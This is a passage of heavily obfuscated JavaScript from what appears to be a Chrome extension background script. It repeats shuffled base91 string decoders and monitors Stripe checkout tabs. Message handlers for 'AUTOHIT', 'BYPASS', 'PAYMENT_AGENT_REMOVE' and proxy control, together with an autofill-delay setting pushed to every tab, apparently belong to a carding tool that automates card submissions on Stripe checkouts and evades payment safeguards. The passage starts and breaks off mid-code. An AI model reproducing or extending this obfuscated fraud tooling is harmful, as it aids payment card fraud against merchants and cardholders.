     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    chrome.tabs.query(
      {
        ["active"]: true,
        ["url"]: ["*://*.stripe.com/*", "*://buy.stripe.com/*"],
      },
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns computed values.
       */
      (items) => {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function callbackFnAgain(callArgumentFifth) {
          var base91Alphabet =
              '1yX_]xCne0F2sBP(#a{DV4J@8wgtr)bq[kz:imTLhpcAI;j!voO<>6Y9KdMH/E&3+u,=.|`f^?7RZS*GQlU"W$%}~5N',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        items.forEach((callArgumentFifth) => {
          inspectBrowserTabs(callArgumentFifth.id);
        });
      },
    );
  }
}
// ── function: chrome.tabs.update, chrome.tabs, chrome.runtime.getURL ──
/*
 * SUMMARY: Inspects browser tabs. Takes one argument (callArgumentFifth). Returns computed values.
 */
function inspectBrowserTabs(callArgumentFifth) {
  if (unknown === "conflict") {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
     */
    function callbackFnBackup(callArgumentOther) {
      var base91Alphabet =
          'A2X:6T`)"Ybx]c_s($|L;?i=SrUG[&4W^3hpOK,QB8vmyq*aMC1Hf!Pjol{0.RuDVeEF@d/ItgJ9Z%n<5zk}#w~+>7N',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentBackup,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentOther || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentBackup = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentBackup |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentBackup & 255);
            callArgumentBackup >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    chrome.tabs.update(callArgumentFifth, {
      ["url"]: chrome.runtime.getURL("blocked.html"),
    });
    return true;
  }
  return false;
}
// ── init block: chrome.runtime.onInstalled.addListener, chrome.runtime.onInstalled, chrome.runtime ──
chrome.runtime.onInstalled.addListener(() => {
  loadFromLocalStoreMethod();
});
chrome.action.onClicked.addListener(
  /*
   * SUMMARY: Inspects browser tabs. Returns computed values.
   */
  () => {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    function addedListenerHandler(callArgumentFifth) {
      var base91Alphabet =
          '*Tm^x?:9.KkYU]Ozjr,Efq2da5Ceu+7`B)>@_0[;sX(I"gpH}SQyn#R=Vh1GJi6Nwto~Ml{v$W!PF4AZ3L|c/<Db8%&',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = addedListenerHandler(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    callbackFnSecond();
    if (unknown === "conflict") {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function addedListenerHandlerAlt(callArgumentFifth) {
        var base91Alphabet =
            'uTgfWdckIXm}qNb~FP5_Dtvz*j9w]l4J<76nO+`"|#8^MYRxy1!:&/{,p@C>)(L3Z0K?Shs%BiGV$;eE2or=[H.aAQU',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = addedListenerHandlerAlt(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      chrome.tabs.create({
        ["url"]: chrome.runtime.getURL("blocked.html"),
      });
    } else {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function addedListenerHandlerAlt(callArgumentFifth) {
        var base91Alphabet =
            '2u~{H/rf4Mj!E%ew^&V3:t)k.`hOqg#XG8mPa*$JQ;@N+lL>5C6bD[zI,=ov0"pR?i}n7xFd|WUTBZ1Y]S9A_cKs<y(',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = addedListenerHandlerAlt(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      chrome.tabs.create({
        ["url"]: chrome.runtime.getURL("settings.html"),
      });
    }
  },
);
chrome.tabs.onUpdated.addListener(
  /*
   * SUMMARY: Runs a block of module logic. Takes 3 arguments (callArgumentFifth, status, url). Returns computed values.
   */
  (callArgumentFifth, status, url) => {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
     */
    function addedListenerHandler(callArgumentOther) {
      var base91Alphabet =
          'dv1Ou[A#iB9r?qQ;5H"fEeCI4<DyU7%Jahz8.R,&Lx]o{S|~Yc$=K6nmNFgtwjX+>):pkP}V32G*Zl0!`_@(^M/WTbs',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentBackup,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentOther || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentBackup = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentBackup |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentBackup & 255);
            callArgumentBackup >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = addedListenerHandler(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    if (status.status === "complete" && url.url && url.url.includes("stripe.com")) {
      inspectBrowserTabs(callArgumentFifth);
    }
  },
);
chrome.runtime.onMessage.addListener(
  /*
   * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and schedules delayed work and reads the system clock. Takes 3 arguments (event, tab, callback). Returns computed values.
   */
  (event, tab, callback) => {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    function addedListenerHandler(callArgumentFifth) {
      var base91Alphabet =
          'FcB;s<OZqTSMJ@A!ma|uQtn)E>N$_+i^dYI:7P6e?U.Hb2g[rC}3l*K5`hpVLkyDvoW{(X048j#w&fGx%,="]/z~19R',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
     */
    function getDecodedString(decodeFn) {
      if (typeof decodedStringCache[decodeFn] === "undefined") {
        return (decodedStringCache[decodeFn] = addedListenerHandler(stringList[decodeFn]));
      }
      return decodedStringCache[decodeFn];
    }
    const tabMap = tab.tab ? tab.tab.id : "popup",
      joinedText = "" + event.type + "_" + Date.now();
    if (set.has(joinedText)) {
      return true;
    }
    set.add(joinedText);
    setTimeout(() => {
      return set.delete(joinedText);
    }, 1000);
    if (!mapInstance.has(tabMap)) {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function addedListenerHandlerNext(callArgumentFifth) {
        var base91Alphabet =
            'R4,rNuK<y%d2gqS@Zv>1)=(/3?0X"*b&Lk[Bnh!U;}^~swtGW]+M`:z{x|$67_fT98p.o5Y#AFjelVCEQcImHiOaJPD',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = addedListenerHandlerNext(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      mapInstance.set(tabMap, new Set());
    }
    mapInstance.get(tabMap).add(callback);
    const addedListenerHandlerAlt = () => {
      buildHasDelete(tabMap);
    };
    if (tab.tab) {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function addedListenerHandlerNext(callArgumentFifth) {
        var base91Alphabet =
            'dGIRa8!|Muxgk)$~4}HVX/;]FfT9y6EY<Dez&,5i7+`%Pv?n{1Z0:2mjtO#N.*>p=[QJlqwCobU"3@^SK_BrcWLAs(h',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = addedListenerHandlerNext(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      chrome.tabs.onRemoved.addListener((callArgumentFifth) => {
        if (callArgumentFifth === tabMap) {
          addedListenerHandlerAlt();
        }
      });
    }
    try {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function addedListenerHandlerNext(callArgumentFifth) {
        var base91Alphabet =
            '@CKbYHBFfoQhDXSRaTdcqAItNsULWiljOZrkGPEM.x`pVm8,n*0[|%g_Je=7>/23<4uv&!^9]{)56w?#;:$~("z+1}y',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = addedListenerHandlerNext(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      switch (event.type) {
        case "CHECK_PROXY_CONTROL":
          {
            callbackFnSecond();
            callback({
              ["canControl"]: unknown === "controlled" || unknown === "not_controlled",
            });
          }
          return true;
        case "MODE_AUTOHIT":
          chrome.storage.local.set(
            {
              ["mode"]: "AUTOHIT",
            },
            () => {
              callback({
                ["status"]: "Mode set to AUTOHIT",
              });
            },
          );
          return true;
        case "MODE_BYPASS":
          chrome.storage.local.set(
            {
              ["mode"]: "BYPASS",
            },
            () => {
              callback({
                ["status"]: "Mode set to BYPASS",
              });
            },
          );
          return true;
        case "GET_MODE":
          callback({
            ["mode"]: autohit,
          });
          return true;
        case "UPDATE_AUTOFILL_SETTINGS":
          if (event.settings && typeof event.settings.autofillDelay !== "undefined") {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
             */
            function addedListenerHandlerVariant(callArgumentBackup) {
              var base91Alphabet =
                  'luw$!?S4<#o3@HT,d92OX;y:kic[_F/`Y=Gx)5vbjNs>0+zV1WD6|arMKB7ZpPe^{&J%}.R(]~8"*AqhEQLCtfIgmUn',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentAgain,
                loopCounterVariant,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentBackup || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentAgain = 0;
              loopCounterVariant = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentAgain |= lastValue << loopCounterVariant;
                  loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentAgain & 255);
                    callArgumentAgain >>= 8;
                    loopCounterVariant -= 8;
                  } while (loopCounterVariant > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = addedListenerHandlerVariant(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            chrome.storage.local.set(
              {
                ["autofillDelay"]: event.settings.autofillDelay,
              },
              /*
               * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Returns computed values.
               */
              () => {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                 */
                function callbackFnBackup(callArgumentBackup) {
                  var base91Alphabet =
                      'PCTjghJHBYdoeN1/8_A^zD34c;t)>sKrS`,yRn"xLl{EOwkpfv!][VU|5uG7*M+@X&Q2~9Wqb<0FI#a.m?$=i%(6:}Z',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentAgain,
                    loopCounterVariant,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentBackup || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentAgain = 0;
                  loopCounterVariant = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentAgain |= lastValue << loopCounterVariant;
                      loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentAgain & 255);
                        callArgumentAgain >>= 8;
                        loopCounterVariant -= 8;
                      } while (loopCounterVariant > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
                chrome.tabs.query(
                  {},
                  /*
                   * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (items). Returns computed values.
                   */
                  (items) => {
                    items.forEach(
                      /*
                       * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (callArgumentBackup). Returns computed values.
                       */
                      (callArgumentBackup) => {
                        try {
                          /*
                           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
                           */
                          function forEachAction(callArgumentAgain) {
                            var base91Alphabet =
                                'AP0[/=hSenjRDabZ9i`OtHQ:LTl~pIx()}Es,6Uq$#f1GKu{!mYv%dXrM<+7Bk^]oFJCgzcNWy3;|?2@5w*4>8"._V&',
                              encodedText,
                              encodedLength,
                              outputBytes,
                              callArgumentMore,
                              loopCounterVariant,
                              lastValue,
                              charIndex;
                            encodedText = "" + (callArgumentAgain || "");
                            encodedLength = encodedText.length;
                            outputBytes = [];
                            callArgumentMore = 0;
                            loopCounterVariant = 0;
                            lastValue = -1;
                            for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                              var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                              if (indexofMap === -1) continue;
                              if (lastValue < 0) {
                                lastValue = indexofMap;
                              } else {
                                lastValue += indexofMap * 91;
                                callArgumentMore |= lastValue << loopCounterVariant;
                                loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                                do {
                                  outputBytes.push(callArgumentMore & 255);
                                  callArgumentMore >>= 8;
                                  loopCounterVariant -= 8;
                                } while (loopCounterVariant > 7);
                                lastValue = -1;
                              }
                            }
                            if (lastValue > -1) {
                              outputBytes.push((callArgumentMore | (lastValue << loopCounterVariant)) & 255);
                            }
                            return callbackFnNext(outputBytes);
                          }
                          /*
                           * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                           */
                          function getDecodedString(decodeFn) {
                            if (typeof decodedStringCache[decodeFn] === "undefined") {
                              return (decodedStringCache[decodeFn] = forEachAction(stringList[decodeFn]));
                            }
                            return decodedStringCache[decodeFn];
                          }
                          chrome.tabs.sendMessage(callArgumentBackup.id, {
                            ["type"]: "AUTOFILL_DELAY_UPDATED",
                            ["delay"]: event.settings.autofillDelay,
                          });
                        } catch (caughtError) {
                          /*
                           * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentAgain). Returns computed values.
                           */
                          function forEachAction(callArgumentAgain) {
                            var base91Alphabet =
                                '_Cuy;(pf]&rG4%=,.SRBIZH8X9eMVFk[/qYjgEdP3l:vQKWatzDL>~)^7w2?1nci<06!@A"{$`*s+xJ|bomONT}Uh5#',
                              encodedText,
                              encodedLength,
                              outputBytes,
                              callArgumentMore,
                              loopCounterVariant,
                              lastValue,
                              charIndex;
                            encodedText = "" + (callArgumentAgain || "");
                            encodedLength = encodedText.length;
                            outputBytes = [];
                            callArgumentMore = 0;
                            loopCounterVariant = 0;
                            lastValue = -1;
                            for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                              var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                              if (indexofMap === -1) continue;
                              if (lastValue < 0) {
                                lastValue = indexofMap;
                              } else {
                                lastValue += indexofMap * 91;
                                callArgumentMore |= lastValue << loopCounterVariant;
                                loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                                do {
                                  outputBytes.push(callArgumentMore & 255);
                                  callArgumentMore >>= 8;
                                  loopCounterVariant -= 8;
                                } while (loopCounterVariant > 7);
                                lastValue = -1;
                              }
                            }
                            if (lastValue > -1) {
                              outputBytes.push((callArgumentMore | (lastValue << loopCounterVariant)) & 255);
                            }
                            return callbackFnNext(outputBytes);
                          }
                          /*
                           * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                           */
                          function getDecodedString(decodeFn) {
                            if (typeof decodedStringCache[decodeFn] === "undefined") {
                              return (decodedStringCache[decodeFn] = forEachAction(stringList[decodeFn]));
                            }
                            return decodedStringCache[decodeFn];
                          }
                          console.log("Error sending message to tab:", caughtError);
                        }
                      },
                    );
                  },
                );
                callback({
                  ["status"]: "success",
                  ["message"]: "Autofill delay updated",
                });
              },
            );
            return true;
          }
          break;
        case "PAYMENT_AGENT_REMOVE":
          chrome.storage.local.set(
            {
              ["paymentAgentRemove"]: true,
            },
            () => {
              callback({
                ["status"]: "Payment Agent Remove enabled",
              });
            },
          );
          return true;
        case "NO_PAYMENT_AGENT_REMOVE":
          chrome.storage.local.set(
            {
              ["paymentAgentRemove"]: false,
            },
            /*
             * SUMMARY: Runs a block of module logic. Returns computed values.
             */
            () => {
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
               */
              function callbackFnBackup(callArgumentBackup) {
                var base91Alphabet =
                    ';"/MSqGD|>Vn%0mzehl:=oy*LR&UCZ1Y7$J9#xwrKs8.}T(~)H]W_Ft+Pd!a{jQ@65NOv<kf2`iEgA?3IBX,bcu4^[p',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  callArgumentAgain,
                  loopCounterVariant,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentBackup || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                callArgumentAgain = 0;
                loopCounterVariant = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (indexofMap === -1) continue;
                  if (lastValue < 0) {
                    lastValue = indexofMap;
                  } else {
                    lastValue += indexofMap * 91;
                    callArgumentAgain |= lastValue << loopCounterVariant;
                    loopCounterVariant += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(callArgumentAgain & 255);
                      callArgumentAgain >>= 8;
                      loopCounterVariant -= 8;
                    } while (loopCounterVariant > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((callArgumentAgain | (lastValue << loopCounterVariant)) & 255);
                }
                return callbackFnNext(outputBytes);
              }
              /*
               * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
               */
              function getDecodedString(decodeFn) {
                if (typeof decodedStringCache[decodeFn] === "undefined") {
                  return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
                }
                return decodedStringCache[decodeFn];
              }
              callback({
                ["status"]: "Payment Agent Remove disabled",
              });
            },
          );
          return true;
        case "GET_PAYMENT_AGENT_STATUS":
          chrome.storage.local.get(
            "paymentAgentRemove",
            /*
